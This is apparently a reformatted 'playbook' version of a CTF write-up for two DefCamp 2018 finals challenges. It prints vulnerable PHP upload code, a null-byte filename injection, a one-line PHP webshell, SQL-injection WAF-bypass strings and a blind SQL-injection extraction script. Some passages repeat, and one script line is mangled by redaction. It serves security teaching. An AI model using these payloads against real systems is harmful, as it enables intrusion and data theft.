# DefCamp CTF Finals 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DBB4278A1CD77A82`
> Repository: balsn/ctf_writeup
> Original path: 20181108-defcampctffinal/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181108-defcampctffinal/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 20181108 Defcampctffinal
**Difficulty:** 

## Description

(shw, bookgin, RB363, written by bookgin) Here is the server source code: First let's try to overwrite $name by injecting data of this line $payload = "data=$data&name=$name"; Both uniqid() and time() are predicable, so we can infer the filename. After checking the content, we found that the null byte injection works because curl seems to truncate the data after a null byte. Than, intuitively, we should create a webshell by modifying the ext here: However this is a pitfall. Because of the precedence of operators, the tenary is not working as expected: But can we still create a file with extension php? Take a closer look of the lines below: If we can make $decoded empty, the filename will not

## Concept

(shw, bookgin, RB363, written by bookgin) Here is the server source code: First let's try to overwrite $name by injecting data of this line $payload = "data=$data&name=$name"; Both uniqid() and time() are predicable, so we can infer the filename. After checking the content, we found that the null byte injection works because curl seems to truncate the data after a null byte. Than, intuitively, we should create a webshell by modifying the ext here: However this is a pitfall. Because of the precedence of operators, the tenary is not working as expected: But can we still create a file with extension php? Take a closer look of the lines below: If we can make $decoded empty, the filename will not

## Objective

Reproduce the documented solution for DefCamp CTF Finals 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Scribbles
- Scribbles (command 2)
- Scribbles (command 3)
- Postscript

## Tools

curl, python, file

## Phases

### analysis: Scribbles

(shw, bookgin, RB363, written by bookgin) Here is the server source code: First let's try to overwrite $name by injecting data of this line $payload = "data=$data&name=$name"; Both uniqid() and time() are predicable, so we can infer the filename. After checking the content, we found that the null byte injection works because curl seems to truncate the data after a null byte. Than, intuitively, we should create a webshell by modifying the ext here: However this is a pitfall. Because of the preced

```php
hash_hmac('md5', $payload, FLAG),
    'payload' => $payload,
  ]);

  $ch = curl_init();
  curl_setopt($ch, CURLOPT_URL, "http://127.0.0.1" . $_SERVER['REQUEST_URI'] . "?action=log");
  curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
  curl_setopt($ch, CURLOPT_POST, 1);
  curl_setopt($ch, CURLOPT_POSTFIELDS, $post);

  echo curl_exec($ch);

} else {

  if (hash_hmac('md5', $_POST['payload'], FLAG) !== $_POST['signature']) {
    echo 'FAIL';
    exit;
  }

  parse_str($_POST['payload'], $payload);

  $target = 'files/' . time() . '.' . substr($payload['name'], -20);
  $contents = $payload['data'];
  $decoded = base64_decode($contents);
  $ext = 'raw';

  if (isset($payload['ext'])) {
    $ext = (
      ( $payload['ext'] == 'j' ) ? 'jpg' :
      ( $payload['ext'] == 'p' ) ? 'php' :
      ( $payload['ext'] == 'r' ) ? 'raw' : 'file'
    );
  }

  if ($decoded !== '') {
    $contents = $decoded;
    $target .= '.' . $ext;
  }

  if (strlen($contents) > 37) {
    echo 'FAIL';
    exit;
  }

  file_put_contents($target, $contents);

  echo 'OK';
}
```

### analysis: Scribbles (command 2)

(shw, bookgin, RB363, written by bookgin) Here is the server source code: First let's try to overwrite $name by injecting data of this line $payload = "data=$data&name=$name"; Both uniqid() and time() are predicable, so we can infer the filename. After checking the content, we found that the null byte injection works because curl seems to truncate the data after a null byte. Than, intuitively, we should create a webshell by modifying the ext here: However this is a pitfall. Because of the preced

```php
$data="a&name=sl0wp0ke.php\x00";
```

### analysis: Scribbles (command 3)

(shw, bookgin, RB363, written by bookgin) Here is the server source code: First let's try to overwrite $name by injecting data of this line $payload = "data=$data&name=$name"; Both uniqid() and time() are predicable, so we can infer the filename. After checking the content, we found that the null byte injection works because curl seems to truncate the data after a null byte. Than, intuitively, we should create a webshell by modifying the ext here: However this is a pitfall. Because of the preced

```php
if (isset($payload['ext'])) {
    $ext = (
      ( $payload['ext'] == 'j' ) ? 'jpg' :
      ( $payload['ext'] == 'p' ) ? 'php' :
      ( $payload['ext'] == 'r' ) ? 'raw' : 'file'
    );
  }
```

### analysis: Postscript

The shortest payload I can think of is: This payload may not work but I think it's worth to mention:)

```php
<?=`. ./?*=*`;
```

### analysis: TicketCore

(bookgin, sasdf, sces60107, written by bookgin) In the challenge we can retrieve ticket with this API: Each ticket has a unique code. Let's do some fuzzing first: This is apparently a SQL injection challenge, and our main objective is to retrieve the ticket no.1. if,and,or is WAFed, but we can still use && || to execute blind SQL injection. Let's try to extract the code of first ticket (The error message indicates that the column is named code) to see if it's the flag. The flag format is <REDACTED_FLAG>

```bash
/2006 #get ticket 2006
/000002006.000 #get tieckt 2006
/and # WAF
/drop # WAF
/if #WAF
/' # Server 500 Error
/'=' # get ticket 2006
/1 #This is a private VIP ticket that only real hackers have access to it!
```

**Expected:** https://ticketcore.dctf18-finals.def.camp/printable-ticket/2006
https://ticketcore.dctf18-finals.def.camp/printable-ticket/2007

### analysis: TicketCore (command 2)

(bookgin, sasdf, sces60107, written by bookgin) In the challenge we can retrieve ticket with this API: Each ticket has a unique code. Let's do some fuzzing first: This is apparently a SQL injection challenge, and our main objective is to retrieve the ticket no.1. if,and,or is WAFed, but we can still use && || to execute blind SQL injection. Let's try to extract the code of first ticket (The error message indicates that the column is named code) to see if it's the flag. The flag format is <REDACTED_FLAG>

Documented artifact:
# get ticket 2006
/'=''&& 'hello='hello' || 'a'='
# ticket not found
/'=''&& 'hello='world' || 'a'='

**Expected:** https://ticketcore.dctf18-finals.def.camp/printable-ticket/2006
https://ticketcore.dctf18-finals.def.camp/printable-ticket/2007

### analysis: TicketCore (command 3)

(bookgin, sasdf, sces60107, written by bookgin) In the challenge we can retrieve ticket with this API: Each ticket has a unique code. Let's do some fuzzing first: This is apparently a SQL injection challenge, and our main objective is to retrieve the ticket no.1. if,and,or is WAFed, but we can still use && || to execute blind SQL injection. Let's try to extract the code of first ticket (The error message indicates that the column is named code) to see if it's the flag. The flag format is <REDACTED_FLAG>

Documented artifact:
# return first ticket
/'=''&& (select code from tickets where id = 1)>'DCT' && (select code from tickets where id = 1)<'DCU'|| 'a'='

**Expected:** https://ticketcore.dctf18-finals.def.camp/printable-ticket/2006
https://ticketcore.dctf18-finals.def.camp/printable-ticket/2007

### exploitation: Solution 1

0x and most string function are WAFed. Eventually we use 0b00000001 to represent a string. The string comparision in MYSQL is case insensitive, but since the flag is in hex digit format it's fine. Reference: spyclub inctf 2018 writeup

```python
#!/usr/bin/env python3
from urllib.parse import quote
import string
import requests
import base64
def b64(s):
    return base64.b64encode(s.encode()).decode()

s = requests.session()
cookies ={
# omitted
}
 
test = 'https://ticketcore.dctf18-finals.def.camp/printable-ticket/'

def isCorrect(r):
    if r.status_code != 200:
        print('syntax error')
        return  False
    if 'WAF 1337 Alert!' in r.text:
        print('WAF')
        return False
    elif 'Hmm, the ticket code is empty or missing. Please contact support!' in r.text:
        return False
    else:
        return True

def isWAF(r):
    return 'WAF 1337 Alert!' in r.text

flag = '<REDACTED_FLAG>0123456789abcdef':
        print(i)
        larger_than = '0b' + ''.join(['{:08b}'.format(ord(j)) for j in flag]) + '{:08b}'.format(ord(i)) + '00000000'
        less_than = '0b' + ''.join(['{:08b}'.format(ord(j)) for j in flag]) + '{:08b}'.format(ord(i)) + '01011010'
        print(larger_than)
        r = s.get(test + quote(f"'=''&& (select code from tickets where id = 1) > {larger_than} && (select code from tickets where id = 1) < {less_than} || 'a'='"), cookies=cookies)
        if isCorrect(r):
            print('bingo')
            bingo = True
            flag += i
            print('flag', flag)
            break
        else:
            print('nope')
    if not bingo:
        print('not found next char .....')
        print(flag)
        exit(0)
```

### exploitation: Solution 2

It's worth to mention that the challenge filters all the string functions and almost all crypto functions. The only function we can use is to_base64. Thus another solution is to encoded the flag in base64 format and compare with the string. However because the base64-encoded flag contains if which is filtered, we have to encode the flag twice and perform the string comparison. Note that MySQL always perform case-insensitive comparison, so we'll lost the information of the case in base64. However

Documented artifact:
// return 1
// note substr index starts from 1
select substr(to_base64("aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"),77,1)="\n"

**Expected:** output is more than 76 bytes.

## Failed Approaches / Negative Results

- retrieve FLAG of hash_hmac
- Although we can control the payload, we can't even get the signature. The request is sent to localhost.
- SSRF in http_build_query
- Nope, the request is sent to localhost.
- Using Unicode to bypass strlen check
- but strlen("我") === 3 It will return the number of bytes.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20181108-defcampctffinal/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181108-defcampctffinal/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
